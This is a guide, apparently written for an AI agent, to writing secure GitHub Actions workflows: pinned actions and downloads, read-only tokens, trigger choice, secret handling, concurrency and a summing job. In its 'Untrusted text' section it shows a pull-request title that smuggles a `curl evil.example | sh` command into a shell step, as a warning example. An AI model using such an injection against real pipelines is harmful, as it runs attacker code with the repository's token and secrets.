# Workflow files

Read this before you write or review a GitHub Actions workflow file.
Each section gives rules of "Workflow files" in
[SKILL.md](../SKILL.md), with their reasons, examples and detail
that only some changes need.
[The example workflow](../examples/workflow.yml) shows them in one
file. [Sources](sources.md) quotes the guide each rule comes from.

## Contents

- Pin actions to a commit SHA
- Pin what a step downloads
- Token rights
- Untrusted text
- Triggers
- Secrets
- Time limits and replaced runs
- Order, caches and tools
- One job that sums up the others

## Pin actions to a commit SHA

A tag such as `v4` is a name the action's owner can move to other
code. A commit SHA cannot change. Keep the version in a comment, so a
person and an update tool can read which release it is.

```yaml
# Bad: the tag can move.
- uses: actions/checkout@v4

# Good: a full SHA, with the release it belongs to.
- uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
```

Look the SHA up; a SHA typed from memory may name no commit, or
another one:

```sh
git ls-remote https://github.com/actions/checkout 'refs/tags/v4.4.0*'
```

When the output has a line that ends in `^{}`, use that line's SHA.
It is the commit of a tag that has its own message.

Pinned actions get no updates on their own. A
`.github/dependabot.yml` entry for the `github-actions` ecosystem
makes a pull request propose each new SHA. When the repository has
none, say so in your report, so the user can add one.

## Pin what a step downloads

A step that fetches "the latest" tool can fail, or change what it
checks, with no change in the repository.

- Download a tool by its version, and compare the file with a hash
  kept in the workflow:

  ```yaml
  - name: install the scanner
    env:
      SCANNER_VERSION: 8.21.2
      SCANNER_SHA256: <the hash the release page gives>
    run: |
      curl --fail --location --silent --show-error --output scanner.tar.gz \
        "https://example.com/scanner/v${SCANNER_VERSION}/scanner_linux_x64.tar.gz"
      echo "${SCANNER_SHA256}  scanner.tar.gz" | sha256sum --check
  ```

- Name a tool that a runner starts by version too, such as
  `uvx pytest@<version>`, or install from a lockfile with the command
  that reads it, such as `npm ci` or `uv sync --locked`.
- Pin a container image by digest: `image: ubuntu@sha256:<digest>`.
- Pin each language's toolchain by version, in the language's own
  file where it has one, such as `rust-toolchain.toml` or `go.mod`.
  A linter or formatter that changes with each release then cannot
  fail every pull request on the day the runner image updates.
- Name the runner image by release, such as `ubuntu-24.04`, when the
  job's result depends on what the image holds.

## Token rights

Each run gets a token for the repository. A step that an attacker
controls can use every right the token has, so give it the fewest.

```yaml
permissions:
  contents: read

jobs:
  publish:
    permissions:
      contents: write
```

- Put the read-only block at the top of every workflow. The
  repository's default may be read-only today, and a setting someone
  can change is not a rule in the file.
- Grant a write right at the job that needs it, never for the whole
  workflow.
- Give a job that runs a pull request's code a read-only token.
  Split a workflow that builds and publishes into a build job with
  `contents: read` and a publish job that runs only on the default
  branch.
- Checkout keeps the token in a file on the runner, where every
  later step can read it. Turn that off in each job that does not
  push:

  ```yaml
  - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
    with:
      persist-credentials: false
  ```

## Untrusted text

A pull request's title, text, branch name and commit messages are
written by whoever opened it. GitHub pastes a `${{ }}` expression
into the script before the shell reads it, so text inside one runs
as code.

```yaml
# Bad: a title such as `"; curl evil.example | sh; "` runs.
- run: ./ci/check-title "${{ github.event.pull_request.title }}"

# Good: the shell reads the title as one value.
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: ./ci/check-title "$PR_TITLE"
```

## Triggers

`pull_request` runs a pull request's code with a read-only token and
no secrets when it comes from a fork. `pull_request_target` runs
with the base repository's token and secrets. Under it, a step that
checks out or builds the pull request's code hands those to the pull
request's author.

- Use `pull_request` for checks.
- When a job needs `pull_request_target`, such as to label a pull
  request, it never checks out, builds or runs the pull request's
  code.

## Secrets

- Never write a secret's value into a workflow file. Read it from
  the `secrets` context.
- Pass each secret by name to the one step that needs it, through
  `env:`. Never pass the whole `secrets` context to a step or to a
  called workflow.
- Make a job that needs a secret fail when the secret is empty.
  Otherwise a job that skips its work looks like a pass:

  ```sh
  if [[ -z "${SCAN_TERMS:-}" ]]; then
      echo "SCAN_TERMS is not set; refusing to scan nothing" >&2
      exit 1
  fi
  ```

- A pull request from a fork gets no secrets, as "Triggers" says,
  and GitHub treats one that Dependabot opens the same way. That
  test would fail on each of them. Skip the job there, and keep the
  test for every other run:

  ```yaml
  scan:
    if: >-
      ${{ !github.event.pull_request.head.repo.fork
      && github.event.pull_request.user.login != 'dependabot[bot]' }}
  ```

  On a push the event has no pull request, so the job runs. An `if:`
  cannot read the `secrets` context, so test for the fork and never
  for the secret. The summing job below counts a skipped job as
  passed.

## Time limits and replaced runs

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.event.pull_request.number || github.run_id }}
  cancel-in-progress: true

jobs:
  check:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
```

- Set `timeout-minutes` on every job, a little above its slowest
  good run. Read that time from the recent runs.
- GitHub lets one run of a group run and one wait. A new run takes
  the place of the waiting one, which is cancelled. With
  `cancel-in-progress: true` it also cancels the running one.
- The group above holds a pull request's number, so a new push
  cancels that pull request's older run.
- A run outside a pull request has no such number, so its group ends
  in its run ID and holds only that run. Each push to the default
  branch then finishes, and each commit there has a result. A group
  named for the branch alone would cancel a waiting run when a third
  push arrives.
- Start the group with `github.workflow`. Two workflow files with
  the same group name cancel each other's runs.
- Give a release workflow one fixed group, such as `release`, with
  `cancel-in-progress: false`. A release cancelled partway can leave
  a tag with no files. A second release then waits for the first.
  A third one cancels the waiting second before it starts, so start
  that one again.

## Order, caches and tools

- Jobs run side by side unless one `needs` another. Where the tests
  take minutes, give format and lint a job of their own, so that
  their result arrives in the first minute. That job still runs one
  command, such as `make lint`. Every other new check joins the
  command of the job it belongs in, as "One command per job" in
  [SKILL.md](../SKILL.md) says.
- Cache what a job downloads or builds again on each run, such as
  dependencies. A cache is a copy that can be lost, so the job must
  pass with an empty one.
- Download a tool's release archive, as "Pin what a step downloads"
  shows, instead of building the tool from source on each run.
- A step that reads every package source of the runner can fail
  when one source it does not need is down. `apt-get update` does
  this:
  a runner image also lists the sources of other vendors' tools.
  Point it at the one file the job needs, and make it retry a failed
  download:

  ```sh
  # Bad: can fail when any source on the runner is down.
  sudo apt-get update

  # Good: reads only Ubuntu's own sources, and tries a file 3 times.
  sudo apt-get update \
    -o Dir::Etc::sourcelist=/etc/apt/sources.list.d/ubuntu.sources \
    -o Dir::Etc::sourceparts=- \
    -o Acquire::Retries=3
  ```

  The file name is the one on `ubuntu-24.04`. An older image keeps
  Ubuntu's sources in `/etc/apt/sources.list`.

## One job that sums up the others

Branch protection names required checks by job name. This job is the
only name it needs:

```yaml
  ci-ok:
    if: always()
    needs: [lint, test]
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    steps:
      - name: fail unless each job passed or was skipped
        env:
          RESULTS: ${{ join(needs.*.result, ' ') }}
        run: |
          for result in $RESULTS; do
            case "$result" in
              success | skipped) ;;
              *) echo "a needed job ended as: $result" >&2; exit 1 ;;
            esac
          done
```

- `if: always()` makes the job run when a needed job failed. Without
  it the job is skipped, and GitHub counts a skipped required check
  as passed.
- List every other job in `needs`. A job left out does not gate the
  merge.
- Make the job required only when the user asks, as "Gate merges
  with code" in [SKILL.md](../SKILL.md) says.
